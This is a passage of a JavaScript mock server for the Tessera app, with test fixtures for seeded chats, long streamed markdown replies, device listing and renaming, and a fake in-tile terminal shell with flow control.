      if (s.tool) { items.push(A(...say, CALL(call, s.tool, s.args ?? {})), R(call, s.tool, s.text ?? 'ok', { details: s.details, ...(s.picture && { content: [{ type: 'text', text: s.text ?? 'ok' }, { type: 'image', ...s.picture }] }) })); continue; }
      if (s.fail) { items.push(A(...say, CALL(call, 'whiteboard', { action: 'show', title: s.title ?? 'Failed drawing', html: '<p>x</p>' })), R(call, 'whiteboard', s.fail, { is_error: true })); continue; }
      if (s.share) {
        const file = shareFile({ session_id: id, ...s.share });
        files[s.share.name] = file.id;
        const by = s.by ?? 'share_file';
        items.push(A(...say, CALL(call, by, by === 'whiteboard' ? { action: 'show', title: file.name, file_path: `out/${file.name}` } : { path: `out/${file.name}` })), R(call, by, `Shared ${file.name} in the chat.`, { details: { file } }));
        continue;
      }
      const content = s.markdown ? { type: 'markdown', markdown: s.markdown } : s.image ? { type: 'image', mime: s.mime ?? 'image/png', data: s.image } : { type: 'html', html: s.html ?? '<p>Drawn</p>' };
      const was = boards.get(s.show);
      const board = { id: was?.id ?? `wb_${hex(7)}`, session_id: id, title: s.title ?? was?.title ?? s.show, content, version: (was?.version ?? 0) + 1, created_at: t0, updated_at: t0 + n * MIN, by_user: false, shown_by: call };
      boards.set(s.show, board);
      calls[`${s.show}:${board.version}`] = call;
      const args = { action: 'show', title: board.title, ...(was ? { id: was.id } : {}), ...(content.type === 'html' ? { html: '<!-- visual -->' } : content.type === 'markdown' ? { markdown: content.markdown } : { image_path: 'art/visual.png' }) };
      const shown = boardShown(board, 'none', !!was);
      if (s.legacy) delete shown.details.board.version;
      if (s.inline === false) shown.details.board.inline = false;
      items.push(A(...say, CALL(call, 'whiteboard', args)), R(call, 'whiteboard', shown.text, { details: shown.details }));
    }
    if (turn.answer !== undefined) items.push(A(fill(turn.answer)));
  }
  for (const board of boards.values()) { state.boards.set(board.id, board); broadcast({ type: 'board_updated', board }); }
  const rec = seedSession({ id, title, model, created: t0, updated: now() - MIN, items }, state.providers);
  rec.info.private = priv;
  state.sessions.set(rec.info.id, rec);
  emitSession(rec);
  return { session: rec.info, boards: Object.fromEntries([...boards].map(([name, b]) => [name, b.id])), calls, files };
}
Object.assign(handlers, {
  board_drawn(p) {
    const b = state.boards.get(need(p, 'id'));
    if (!b) throw notFound('no such whiteboard');
    (state.drawn ??= []).push({ id: b.id, version: p.version, drawing: need(p, 'drawing') });
    return null;
  },
  // `mock_board_update { id, html?, title? }` (tests): the board changes outside any call of the chat.
  mock_board_update(p) {
    const b = state.boards.get(need(p, 'id'));
    if (!b) throw notFound('no such whiteboard');
    return showBoard(b.session_id, { id: b.id, title: p.title, content: p.html ? { type: 'html', html: p.html } : b.content, call: p.call }, 'none');
  },
});

// ─── long replies stream without lag ────────────────────────────────────────
// `mock_stream { session_id, size?, text?, chunk?, delay?, thinking?, tool_lines?, seed?, prompt? }` (tests): the
// user asks for a long write-up and the agent streams `size` characters (default 50 000) of real-looking
// markdown — prose, a very long paragraph, lists, tables, code fences, a long unbroken line — as many
// small deltas (`chunk` [min, max] characters every `delay` [min, max] ms; default [2, 12] and [3, 8]).
// `thinking` streams that many characters of reasoning first; `tool_lines` runs a bash call whose output
// streams that many lines before the answer. The text is the same for the same `seed`. Returns
// { ok, text, thinking } at once (the expected sources); the turn plays out after.
// `text` supplies bounded custom markdown for layout fixtures (e.g. an image arriving late).
function streamRng(seed) {
  let a = seed >>> 0 || 1;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
const STREAM_SENTENCES = [
  'The node service keeps a single connection to the server and reconnects with a jittered backoff when the link drops.',
  'Every write goes to the journal first, so a crash in the middle of a sync never leaves a half-applied change behind.',
  'On the Raspberry Pi the bottleneck is the SD card, not the CPU, which is why the cache lives in memory and is flushed every few seconds.',
  'If a backup job overlaps with the nightly scrub, the scrub yields and resumes afterwards instead of fighting for the disk.',
  'The firewall only opens the one port the server listens on; everything else stays on the private network.',
  'Certificates rotate automatically thirty days before they expire, and the old one keeps working until every client has the new one.',
  'A machine that misses three heartbeats in a row is marked unreachable, but its queued work is kept rather than dropped.',
  'Logs are rotated by size rather than by date, because a noisy service can fill a small disk long before midnight.',
  'The dashboard reads from a replica, so a slow query there never blocks the agent that is writing.',
  'When two devices edit the same note, the later edit wins per paragraph and the earlier one is kept as a revision.',
  'Most of the time is spent waiting on the network, so the client pipelines requests instead of sending them one by one.',
  'Thumbnails are generated lazily the first time someone scrolls past an image, and cached next to the original.',
  'A scheduled job runs as the bot that owns it, with exactly the credentials that bot was given and nothing more.',
  'The update script checks the signature of the new binary before it replaces the old one, and keeps the old one for a quick rollback.',
  'Memory use stays flat over a week of uptime; the only growth is the search index, which is compacted on Sundays.',
  'For a workshop this is plenty: two cores and four gigabytes handle a dozen chats and a handful of scheduled duties.',
];
const STREAM_TERMS = ['`tessera-node`', '`journal.db`', '**backoff**', '`--bind 0.0.0.0`', '*the replica*', '`zpool scrub`', '**heartbeat**', '`systemctl restart`', '`/var/lib/tessera`', '[the docs](https://example.com/docs)', '`rsync -a --delete`', '**least privilege**'];
const STREAM_LANGS = ['rust', 'ts', 'bash', 'yaml', 'json', 'python'];
function streamCodeLine(lang, i, r) {
  const n = Math.floor(r() * 900) + 100;
  switch (lang) {
    case 'rust': return i % 7 === 0 ? `    // step ${i}: keep the journal in order` : `    let v${i} = journal.append(Entry::new(${n}, "item-${i}"))?;`;
    case 'ts': return i % 6 === 0 ? `  // ${i}: retry with backoff` : `  const r${i} = await client.request("node.sync", { since: ${n}, limit: ${i * 10} });`;
    case 'bash': return i % 5 === 0 ? `# ${i}: check the disk first` : `rsync -a --delete /srv/data/part-${i}/ backup@nas:/pool/part-${i}/ && echo "part ${i}: ${n} files"`;
    case 'yaml': return i % 4 === 0 ? `# job ${i}` : `  - name: job-${i}\n    schedule: "*/${(i % 50) + 5} * * * *"\n    timeout: ${n}s`;
    case 'json': return `  { "id": ${i}, "host": "node-${i % 9}.lan", "port": ${7000 + (n % 999)}, "ok": ${i % 3 !== 0} },`;
    default: return i % 6 === 0 ? `    # ${i}: drop stale rows` : `    rows_${i} = db.execute("SELECT * FROM jobs WHERE id > ?", (${n},)).fetchall()`;
  }
}
function streamCode(lang, lines, r) {
  const head = { rust: 'fn replay(journal: &mut Journal) -> Result<()> {', ts: 'export async function sync(client: Client) {', python: 'def compact(db):', bash: '#!/bin/sh\nset -eu', yaml: 'jobs:', json: '[' }[lang];
  const tail = { rust: '    Ok(())\n}', ts: '}', python: '    return True', bash: 'echo done', yaml: '', json: '  { "id": 0 }\n]' }[lang];
  const body = Array.from({ length: lines }, (_, i) => streamCodeLine(lang, i + 1, r));
  return ['```' + lang, head, ...body, tail, '```'].filter((l) => l !== '').join('\n');
}
function streamMarkdown(size, seed) {
  const r = streamRng(seed);
  const pick = (a) => a[Math.floor(r() * a.length)];
  const int = (lo, hi) => lo + Math.floor(r() * (hi - lo + 1));
  const sentence = () => {
    const s = pick(STREAM_SENTENCES);
    return r() < 0.35 ? s.replace(/ the (\w+)/, ` the ${pick(STREAM_TERMS)} $1`) : s;
  };
  const para = (n) => Array.from({ length: n }, sentence).join(' ');
  const list = (n, ordered) => Array.from({ length: n }, (_, i) => `${ordered ? `${i + 1}.` : '-'} ${pick(STREAM_TERMS)}: ${sentence()}`).join('\n');
  const table = (rows) => ['| Host | Role | Disk | Uptime | Notes |', '|---|---|---:|---:|---|',
    ...Array.from({ length: rows }, (_, i) => `| node-${i + 1}.lan | ${pick(['server', 'node', 'nas', 'backup'])} | ${int(20, 4000)} GB | ${int(1, 400)} d | ${pick(STREAM_TERMS)} |`)].join('\n');
  const out = ['# Running the workshop: the whole picture', '', para(4), ''];
  // The heavy ones early, so every size meets them.
  const specials = [
    () => ['## A long stretch of prose', '', para(28)],
    () => ['## Every machine', '', table(45)],
    () => ['## The replay loop', '', streamCode('rust', 180, r)],
    () => ['## Everything to check', '', list(70, false)],
    () => ['## One very long line', '', `The pinned key is \`${Array.from({ length: 1400 }, () => '0123456789abcdef'[int(0, 15)]).join('')}\`, and it never wraps on its own.`],
  ];
  let k = 0;
  while (out.join('\n').length < size) {
    const sec = k + 1;
    if (k < specials.length) out.push(...specials[k](), '');
    out.push(`## ${sec + 1}. ${pick(['Storage', 'Networking', 'Backups', 'Updates', 'Monitoring', 'Access', 'Scheduling', 'Recovery'])}`, '', para(int(3, 6)), '');
    if (r() < 0.8) out.push(list(int(5, 12), r() < 0.3), '');
    if (r() < 0.7) out.push(streamCode(pick(STREAM_LANGS), int(12, 45), r), '');
    if (r() < 0.5) out.push(table(int(5, 14)), '');
    if (r() < 0.4) out.push(`> ${sentence()} ${sentence()}`, '');
    out.push(para(int(2, 4)), '');
    k++;
  }
  return out.join('\n').trimEnd();
}
function streamThinking(size, seed) {
  const r = streamRng(seed + 7);
  const out = [];
  let i = 1;
  while (out.join('\n').length < size) {
    out.push(`${i}. ${STREAM_SENTENCES[Math.floor(r() * STREAM_SENTENCES.length)]} Check \`step ${i}\` against the notes before moving on.`);
    if (i % 6 === 0) out.push('', `So far: ${STREAM_SENTENCES[i % STREAM_SENTENCES.length]}`, '');
    i++;
  }
  return out.join('\n');
}
Object.assign(handlers, {
  // Phone performance tests restore these chats through the normal snapshot and mosaic paths.
  mock_phone_lag(p = {}) {
    const calls = Math.max(1, Math.min(4000, p.calls ?? 3000));
    const chats = Math.max(1, Math.min(12, p.chats ?? 1));
    const completed = !!p.completed_helpers;
    const helpers = Math.max(0, Math.min(completed ? 256 : 32, p.helpers ?? 24));
    const model = { provider: 'openrouter', model: 'mistralai/mistral-small-3.2' };
    const prose = 'A realistic long write-up with **emphasis**, a [reference](https://example.com), and details that stay accessible. '.repeat(15);
    const output = Array.from({ length: 600 }, (_, i) => 'Synthetic result line ' + i + ': ' + 'payload '.repeat(8)).join('\n');
    const parents = [];
    for (let c = 0; c < chats; c++) {
      const id = `ses_lag_${hex(6)}`;
      const items = [U('Read these synthetic project files and report.')];
      for (let i = 0; i < calls; i++) {
        if (!p.single_turn && i % 25 === 0) items.push(A(`## Update ${i}\n\n${prose}`), U(`Continue synthetic task ${i}`));
        const call = `${id}-call-${i}`;
        items.push(A(CALL(call, 'read', { path: `/synthetic/file-${i}`, context: i % 10 === 0 ? output : 'small' })), R(call, 'read', i % 10 === 0 ? output : `Synthetic output ${i}`));
      }
      // Completed handoffs and their DMs survive later parent snapshots.
      for (let i = 0; i < Math.min(256, p.handoffs ?? 0); i++) {
        const bot = state.bots[0], dmId = `${id}-dm-${i}`, call = `${id}-handoff-${i}`;
        const dm = seedSession({ id: dmId, title: `Completed bot task ${i}`, kind: 'channel', bot_id: bot.id, model, created: now() - MIN, updated: now(), items: [{ ...U('Synthetic task'), author: `chat:${id}` }, A('Finished synthetic work')] }, state.providers);
        state.sessions.set(dmId, dm); emitSession(dm);
        items.push(A(CALL(call, 'message_bot', { bot: `@${bot.handle}`, message: 'Synthetic task' })), R(call, 'message_bot', 'Handed over', { details: { background: true, bot: `@${bot.handle}`, session_id: dmId } }), { ...U(`[Reply from @${bot.handle} · 1 min · session ${dmId}]\n\nFinished task ${i}`), author: bot.id });
      }
      // Its last turn ended with an answer; without one the agent counts as still at work on it.
      if (p.answered) items.push(A('All of it is read.'));
      // Bot DMs persist incoming authored messages, not ordinary user turns.
      const bot = p.authored_messages ? state.bots[0] : null;
      if (bot) for (const e of items) if (e.kind === 'user') e.author = 'chat:synthetic-sender';
      const rec = seedSession({ id, title: `Synthetic ${calls} calls (${c + 1})`, model, ...(bot ? { kind: 'channel', bot_id: bot.id } : {}), created: now() - 7 * DAY, updated: now() - MIN, items }, state.providers);
      state.sessions.set(id, rec);
      emitSession(rec);
      parents.push(rec.info);
      for (let i = 0; i < helpers; i++) {
        const items = [U('Synthetic read-only check')];
        for (let step = 0; step < (completed ? 20 : 1); step++) {
          const call = `${id}-helper-call-${i}-${step}`;
          items.push(A(CALL(call, 'read', { path: `/synthetic/helper-${i}-${step}` })), R(call, 'read', 'Synthetic helper result'));
        }
        const child = seedSession({ id: `${id}-helper-${i}`, title: `Synthetic helper ${i}`, kind: 'subagent', parent_id: id, parent_call: 'lag-agent', status: completed ? 'idle' : 'running', model, created: now() - MIN + i, updated: now(), items }, state.providers);
        state.sessions.set(child.info.id, child);
        emitSession(child);
      }
    }
    if (p.mosaics) {
      const mosaics = [];
      for (let i = 0; i < parents.length; i += 4) mosaics.push({ id: `mos_lag_${i}`, name: `Synthetic mosaic ${i / 4 + 1}`, layout: 'dwindle', tiles: parents.slice(i, i + 4).map((s) => ({ id: `tile_${s.id}`, session_id: s.id })) });
      setMosaics({ version: state.mosaics.version + 1, mosaics });
    }
    return { parents, entries: state.sessions.get(parents[0].id).entries.length };
  },
  // A test can inspect the UI between deltas without racing the next token.
  mock_stream_delta(p = {}) {
    const rec = getRec(p), session_id = rec.info.id;
    if (!rec.turn && rec.info.status === 'idle' && !p.finish) {
      addEntry(rec, U(p.prompt ?? 'Write the answer.'));
      const turn = rec.turn = new Turn(rec);
      turn.phase = 'stream';
      turn.manualText = { type: 'text', text: '' };
      turn.parts = [turn.manualText];
      setStatus(rec, 'running');
      broadcast({ type: 'stream_started', session_id, model: turn.model });
    }
    const turn = rec.turn;
    const part = turn?.manualText;
    if (!part) throw badRequest('No manual reply to advance');
    if (typeof p.text === 'string' && p.text) {
      part.text += p.text;
      broadcast({ type: 'stream_delta', session_id, delta: { part: 'text', index: 0, text: p.text } });
    }
    if (p.finish) {
      broadcast({ type: 'stream_ended', session_id });
      addEntry(rec, { ...A(part.text), model: turn.model, usage: zeroUsage() });
      rec.turn = null;
      setStatus(rec, 'idle');
    }
    return { ok: true };
  },

  mock_stream(p = {}) {
    const rec = getRec(p);
    if (rec.turn || rec.info.status !== 'idle') throw badRequest('that chat is busy');
    const size = Math.max(200, Math.min(400_000, p.size ?? 50_000));
    const seed = p.seed ?? 1;
    const text = typeof p.text === 'string' ? p.text.slice(0, 400_000) : streamMarkdown(size, seed);
    const thinking = p.thinking ? streamThinking(Math.min(200_000, p.thinking), seed) : undefined;
    const pace = { chunk: p.chunk ?? [2, 12], delay: p.delay ?? [3, 8] };
    const lines = Math.max(0, Math.min(20_000, p.tool_lines ?? 0));
    const scenario = async (t) => {
      if (lines) {
        const out = Array.from({ length: lines }, (_, i) => `test node::sync::case_${String(i + 1).padStart(5, '0')} ... ok (${(i * 7) % 90} ms)`);
        const chunks = [];
        for (let i = 0; i < out.length; i += 4) chunks.push([out.slice(i, i + 4).join('\n') + (i + 4 < out.length ? '\n' : ''), 8]);
        await t.step({ pace, text: 'Running the test suite first.', calls: [{ name: 'bash', args: { command: 'cargo test --workspace' }, exec: { chunks, details: { exit_code: 0 }, text: out.join('\n') } }] });
      }
      await t.step({ pace, thinking, text });
    };
    beginTurn(rec, [{ type: 'text', text: p.prompt ?? 'Write up the whole workshop setup, in detail.' }], { scenario });
    return { ok: true, text, thinking: thinking ?? null };
  },
});

// Persisted long-lived Claude workload for the idle/update performance check.
handlers.mock_ui_busy = (p = {}) => uiBusyFixture(p, { seedSession, addEntry, emitSession, state, Turn, U, A, R, CALL, addNotification });
handlers.mock_transcript_perf = (p = {}) => transcriptPerfFixture(p, { seedSession, emitSession, state, U, A, R, CALL });
// A turn at work after a long wall of steps (dev/live-wall-fixture.mjs): seed, step, prepare, say, extras, finish.
handlers.mock_live_wall = (p = {}) => liveWallFixture(p, { seedSession, addEntry, emitSession, broadcast, setStatus, state, Turn, U, A, R, CALL, TH, showBoard, boardShown, shareFile, zeroUsage, hex });
// ─── end of long replies ─────────────────────────────────────────────────────

// ─── devices: one entry per computer, names ─────────────────────────────────
// Mirrors crates/core/src/engine/devices.rs. Each device may carry what it reported: `client` (app, phone, browser,
// terminal), `key` (its computer key, never sent to clients), `host`, `model`, and `named` (renamed by the user);
// `kind: 'machine'` marks one paired only as a machine. `list_devices` adds `computer` (the id of the first-paired
// device of its computer, the same on every client) and `client` (as said, else guessed from the name).
// `device_hello { client, computer?, host?, model? }` → this device (never renames it); `rename_device { id, name }`
// → the list (the whole computer takes the name; machine-only logins keep theirs; refused when nothing else is
// there). Both broadcast `machines_changed` when something changed. Tests: `mock_devices { add?: Device[],
// machines?: MachineInfo[], browser?: id }` adds devices (the test's own paired device stays), replaces the machines
// and makes a paired device a web browser's login.
const DEVICE_NAME_MAX = 60;
function clientByName(name) {
  const n = name.trim().toLowerCase();
  if (n.startsWith('terminal on ') || n === 'terminal (this machine)') return 'terminal';
  if (n.endsWith('(desktop app)') || ['desktop', 'desktop app', 'linux desktop', 'windows desktop', 'macos desktop'].includes(n)) return 'app';
  if (['android phone', 'android tablet', 'android device', 'ios device'].includes(n)) return 'phone';
  if (['chrome', 'firefox', 'edge', 'safari', 'browser'].some((b) => n === b || n.startsWith(`${b} on `))) return 'browser';
  return 'unknown';
}
function deviceNameHint(d, machineNames) {
  if (d.voice_chat || d.client === 'phone' || d.client === 'browser') return null;
  if (d.host) return d.host;
  const n = d.name.trim();
  const m = /^terminal on (.+)$/i.exec(n) ?? /^(.+)\(desktop app\)$/i.exec(n);
  const h = m?.[1]?.trim();
  return h || machineNames.get(d.id) || null;
}
/** `list[i].computer`: devices with one key are one computer; older ones join a keyed computer by its name when sure. */
function groupComputers(list, keys, machineNames) {
  const n = list.length;
  const parent = list.map((_, i) => i);
  const root = (i) => {
    while (parent[i] !== i) i = parent[i] = parent[parent[i]];
    return i;
  };
  const join = (a, b) => {
    const ra = root(a);
    const rb = root(b);
    parent[Math.max(ra, rb)] = Math.min(ra, rb);
  };
  const byKey = new Map();
  keys.forEach((k, i) => {
    if (!k) return;
    if (byKey.has(k)) join(byKey.get(k), i);
    else byKey.set(k, i);
  });
  const roots = list.map((_, i) => root(i));
  const byName = new Map();
  const kinds = new Map();
  for (let i = 0; i < n; i++) {
    if (!keys[i]) continue;
    kinds.set(roots[i], [...(kinds.get(roots[i]) ?? []), list[i].client]);
    const h = list[i].host?.trim();
    if (h) {
      const at = byName.get(h.toLowerCase()) ?? [];
      if (!at.includes(roots[i])) at.push(roots[i]);
      byName.set(h.toLowerCase(), at);
    }
  }
  const claims = [];
  for (let i = 0; i < n; i++) {
    if (keys[i]) continue;
    const hint = deviceNameHint(list[i], machineNames);
    const at = hint ? byName.get(hint.trim().toLowerCase()) : null;
    if (!at || at.length !== 1) continue;
    if (!(kinds.get(at[0]) ?? []).includes(list[i].client)) claims.push([at[0], i]);
  }
  for (const [r, i] of claims) {
    if (claims.filter(([r2, j]) => r2 === r && list[j].client === list[i].client).length === 1) join(r, i);
  }
  for (let i = 0; i < n; i++) list[i].computer = list[root(i)].id;
}
function deviceList(conn) {
  const ns = notifyState();
  machinesState(); // machines are paired devices too
  const devices = [...state.devices].sort((a, b) => a.created_at - b.created_at);
  const list = devices.map((d) => {
    const client = d.kind === 'machine' ? 'machine' : d.browser ? 'browser' : d.client && d.client !== 'unknown' ? d.client : clientByName(d.name);
    const out = { id: d.id, name: d.name, created_at: d.created_at, last_seen: d.last_seen, current: d.id === conn?.deviceId, notify: !ns.off.has(d.id), online: deviceOnline(d.id), client };
    if (d.voice_chat) Object.assign(out, { voice_chat: d.voice_chat, notify: false, client: 'unknown' });
    // A web browser's login, as the server marks it (`DeviceInfo.browser`).
    if (d.browser) out.browser = true;
    if (d.host) out.host = d.host;
    if (d.model) out.model = d.model;
    if (d.version) out.version = d.version;
    if (d.platform) out.platform = d.platform;
    if (d.named) out.named = true;
    // A web browser using Tessera (DeviceInfo.browser), as the server marks it.
    if (d.browser) out.browser = true;
    return out;
  });
  groupComputers(list, devices.map((d) => d.key ?? null), new Map(machinesState().map((m) => [m.id, m.name])));
  return list;
}
const cleanLine = (s, max) => String(s ?? '').split('\n').map((l) => l.trim()).find(Boolean)?.replace(/[\u0000-\u001f\u007f​-‏‪-‮⁦-⁩]/g, '').slice(0, max) ?? '';
Object.assign(handlers, {
  list_devices: (_p, conn) => deviceList(conn),
  set_device_notify(p, conn) {
    const id = need(p, 'id');
    if (!state.devices.some((d) => d.id === id)) throw notFound('no such device');
    const ns = notifyState();
    if (p.notify) ns.off.delete(id);
    else ns.off.add(id);
    return deviceList(conn);
  },
  device_hello(p = {}, conn) {
    const dev = state.devices.find((d) => d.id === conn?.deviceId);
    if (!dev) throw notFound('no such device');
    const before = JSON.stringify(deviceList(conn));
    if (['app', 'phone', 'browser', 'terminal'].includes(p.client) && dev.kind !== 'machine') dev.client = p.client;
    if (typeof p.computer === 'string' && /^[0-9a-f]{16,64}$/i.test(p.computer)) dev.key = p.computer;
    const host = cleanLine(p.host, 64);
    if (host) dev.host = host;
    const model = cleanLine(p.model, DEVICE_NAME_MAX);
    if (model) dev.model = model;
    if (p.version) dev.version = cleanLine(p.version, 32);
    if (p.platform) dev.platform = cleanLine(p.platform, 64);
    const after = deviceList(conn);
    if (JSON.stringify(after) !== before) broadcast({ type: 'machines_changed' });
    return after.find((d) => d.id === dev.id);
  },
  rename_device(p = {}, conn) {
    const id = need(p, 'id');
    const name = String(p.name ?? '').trim();
    if (!name) throw badRequest('Give it a name.');
    if ([...name].length > DEVICE_NAME_MAX) throw badRequest(`Names can be at most ${DEVICE_NAME_MAX} characters.`);
    if (/[\u0000-\u001f\u007f​-‏‪-‮⁦-⁩]/.test(name)) throw badRequest("Names can't contain line breaks or hidden characters.");
    const list = deviceList(conn);
    const target = list.find((d) => d.id === id);
    if (!target) throw notFound('no such device');
    const renamed = list.filter((d) => (d.id === id || d.computer === target.computer) && d.client !== 'machine');
    if (!renamed.length) throw badRequest(`${target.name} is a machine only: its name can be changed only on that computer (in its Tessera app, or \`tessera node name\`)`);
    for (const d of renamed) {
      const dev = state.devices.find((x) => x.id === d.id);
      log(`device ${d.id} renamed from "${dev.name}" to "${name}" (asked by ${conn?.deviceId ?? '-'})`);
      dev.name = name;
      dev.named = true;
    }
    broadcast({ type: 'machines_changed' });
    return deviceList(conn);
  },
  mock_devices(p = {}) {
    const t = now();
    for (const d of p.add ?? []) state.devices.push({ created_at: t - DAY, last_seen: t - HOUR, current: false, ...d });
    if (Array.isArray(p.machines)) state.machines = p.machines.map(machineCopy);
    for (const d of state.devices) if (d.id === p.browser) d.browser = true;
    broadcast({ type: 'machines_changed' });
    return deviceList(null);
  },
});
// ─── end of devices ──────────────────────────────────────────────────────────

// ─── a terminal in a tile ───────────────────────────────────────────────────
// Mirrors engine/terminals.rs. `terminal_status` → TerminalStatus; `set_terminal_settings { settings }` →
// TerminalStatus (off by default; "sandboxed" needs `sandbox_ok`, "full" is refused with `strict`; off closes them
// all). `terminal_open { machine?, cols, rows }` → TerminalInfo: only over a private connection, on this server when
// it's on, or on a machine whose scope allows it (online, not paused); at most 4 per device and place, 16 per place.
// Turning terminals on or giving them more needs a private connection (narrowing doesn't). A web browser's login
// (`browser: true` device) is never private and may only ask `terminal_status`. The terminal belongs to
// the device that opened it: other devices are told it isn't open. Its output goes only to the connection showing
// it (`terminal_output { id, seq, data: base64 }`), no further than 256 KiB past what was acknowledged
// (`terminal_ack`); `terminal_attach` sends the kept output again from its start; `terminal_detach` and a closed
// connection put it away: it waits `grace_ms`, or for as long as something runs in it (`runs`), and gives way to a new
// one where a limit is reached; `terminal_close` ends it (`terminal_exit`). A device revoked: its terminals end at
// once. The fake shell echoes, edits (Backspace, Ctrl+C, Ctrl+D) and knows `exit [n]`, `stty size`, `whoami`,
// `echo …`, `colors`, `flood <bytes>` (output that waits for acks), and two that run until Ctrl+C: `serve …` and
// `editor`, which has the whole screen.
// `mock_terminal { private?, sandbox_ok?, strict?, supported?, grace_ms?, idle_ms?, end?: { id, code?, reason? },
// restart? }` sets what the server would be (tests; `restart`: it stopped, and started anew) and returns { settings,
// terms: [{ id, owner, conn, machine, cols, rows, produced, acked, max_unacked, inputs, runs }] , audit }.
const TERM_WINDOW = 256 << 10;
const TERM_KEEP = 256 << 10;
const connGone = new Set();
function termState() {
  if (!state.terminals) {
    state.terminals = {
      settings: { access: 'off', idle_minutes: 30 },
      private: true, sandbox_ok: true, strict: false, supported: true, grace_ms: 600_000, idle_ms: 0,
      terms: new Map(), ended: new Map(), audit: [],
    };
  }
  return state.terminals;
}
// A web browser's login: its page comes from whoever serves the address, so it never counts as private.
const termFromBrowser = (conn) => !!state.devices.find((d) => d.id === conn?.deviceId)?.browser;
const TERM_FROM_BROWSER = 'Terminals open only from the Tessera app, not from a web browser.';
// Nor does it get a code: that would let in a login that may do more than itself.
const NO_CODES = 'New devices are added in the Tessera app or with `tessera pair` on the server, not from a web browser.';
function noCodesInBrowser(conn) {
  if (termFromBrowser(conn)) throw new RpcError('unauthorized', NO_CODES);
}
function termStatus(conn) {
  const T = termState();
  return {
    settings: { ...T.settings },
    supported: T.supported,
    sandbox_ok: T.sandbox_ok,
    sandbox: T.sandbox_ok ? 'on (namespaces + Landlock)' : 'off (Settings → Privacy & safety)',
    strict: T.strict,
    private: T.private && !termFromBrowser(conn),
    max_open: 4,
    grace_secs: Math.round(T.grace_ms / 1000),
    open: [...T.terms.values()].filter((t) => !t.setup && t.owner === conn?.deviceId).map(termInfo),
    ...(T.settings.access === 'sandboxed' ? { writable: ['~/Documents', '~/garden', '~/projects', '~/.cache'] } : {}),
    recent: T.audit.slice(0, 30).map(({ id: _id, ...a }) => a),
  };
}
const termInfo = (t) => ({ id: t.id, ...(t.machine ? { machine: t.machine } : {}), place: t.place, sandboxed: t.sandboxed, shell: 'bash', started_at: t.started_at, ...(t.runs && !t.machine ? { runs: t.runs } : {}) });
const termPrompt = (t) => `\x1b[32mme@${t.machine ? 'desktop' : 'mock'}\x1b[0m:\x1b[34m~\x1b[0m$ `;
function termEmit(t, text) {
  const data = Buffer.isBuffer(text) ? text : Buffer.from(text, 'utf8');
  const seq = t.produced;
  t.kept = Buffer.concat([t.kept, data]);
  if (t.kept.length > TERM_KEEP) t.kept = t.kept.subarray(t.kept.length - TERM_KEEP);
  t.produced += data.length;
  if (t.conn && clients.has(t.conn)) {
    t.conn.send({ event: { type: 'terminal_output', id: t.id, seq, data: data.toString('base64') } });
    t.max_unacked = Math.max(t.max_unacked, t.produced - t.acked);
  } else {
    t.acked = t.produced;
  }
}
function termEnd(t, code, reason) {
  const T = termState();
  if (!T.terms.delete(t.id)) return;
  clearTimeout(t.graceTimer);
  clearTimeout(t.idleTimer);
  t.flood = 0;
  const to = t.conn ?? t.lastConn;
  if (to && clients.has(to)) to.send({ event: { type: 'terminal_exit', id: t.id, ...(code != null ? { code } : {}), reason } });
  const a = T.audit.find((x) => x.id === t.id);
  if (a && !a.closed_at) Object.assign(a, { closed_at: now(), ended: reason });
  T.ended.set(t.id, { owner: t.owner, reason });
}
function termPump(t) {
  // `flood`: output as fast as the window lets it go.
  while (t.flood > 0 && termState().terms.has(t.id) && (!t.conn || t.produced - t.acked < TERM_WINDOW)) {
    const n = Math.min(16 << 10, t.flood);
    let line = '';
    while (line.length < n) line += `${String(t.produced + line.length).padStart(9, '0')} y y y y y y y y y y y y\r\n`;
    termEmit(t, line.slice(0, n));
    t.flood -= n;
    if (t.flood <= 0) termEmit(t, termPrompt(t));
  }
}
function termRun(t, line) {
  const cmd = line.trim();
  const [word, ...rest] = cmd.split(/\s+/);
  if (word === 'exit') return termEnd(t, Number(rest[0] ?? 0) || 0, `exited with code ${Number(rest[0] ?? 0) || 0}`);
  let out = '';
  if (!cmd) out = '';
  else if (cmd === 'stty size') out = `${t.rows} ${t.cols}\r\n`;
  else if (cmd === 'whoami') out = 'me\r\n';
  else if (word === 'echo') out = rest.join(' ') + '\r\n';
  else if (cmd === 'colors') out = '\x1b[31mred\x1b[0m \x1b[32mgreen\x1b[0m \x1b[33myellow\x1b[0m \x1b[34mblue\x1b[0m \x1b[1mbold\x1b[0m\r\n';
  else if (word === 'title') out = `\x1b]2;${rest.join(' ')}\x07`;
  else if (word === 'title0') out = `\x1b]0;${rest.join(' ')}\x07`;
  else if (cmd === 'bell') out = '\x07';
  else if (word === 'serve' || word === 'editor') {
    t.runs = cmd;
    return termEmit(t, word === 'serve' ? 'listening on port 5173\r\n' : '\x1b[?1049h\x1b[2J\x1b[H\x1b[7m editor \x1b[0m\r\nfirst line');
  }
  else if (word === 'flood') {
    t.flood = Math.max(1, Math.min(8 << 20, Number(rest[0]) || 1 << 20));
    return termPump(t);
  } else out = `${word}: done (mock shell)\r\n`;
  termEmit(t, out + termPrompt(t));
}
function termType(t, data) {
  if (t.setup) return claudeSetupTyped(t, data);
  t.inputs.push(data);
  if (t.inputs.length > 200) t.inputs.shift();
  // Characters typed are echoed together (a long paste is one piece of output).
  if (t.runs) {
    if (!data.includes('\x03')) return;
    termEmit(t, (t.runs === 'editor' ? '\x1b[?1049l' : '^C\r\n') + termPrompt(t));
    t.runs = null;
    return;
  }
  let echo = '';
  const flush = () => {
    if (echo && termState().terms.has(t.id)) termEmit(t, echo);
    echo = '';
  };
  for (const seqm of data.match(/\x1b\[[A-D]|\x1b.|[\s\S]/g) ?? []) {
    if (!termState().terms.has(t.id)) return;
    if (seqm.startsWith('\x1b')) continue; // arrows and Alt keys: noted in `inputs` only
    if (seqm >= ' ' && seqm !== '\x7f') {
      t.line += seqm;
      echo += seqm;
      continue;
    }
    flush();
    if (seqm === '\r' || seqm === '\n') {
      termEmit(t, '\r\n');
      const line = t.line;
      t.line = '';
      termRun(t, line);
    } else if (seqm === '\x7f' || seqm === '\b') {
      if (t.line) {
        t.line = t.line.slice(0, -1);
        termEmit(t, '\b \b');
      }
    } else if (seqm === '\x03') {
      t.line = '';
      t.flood = 0;
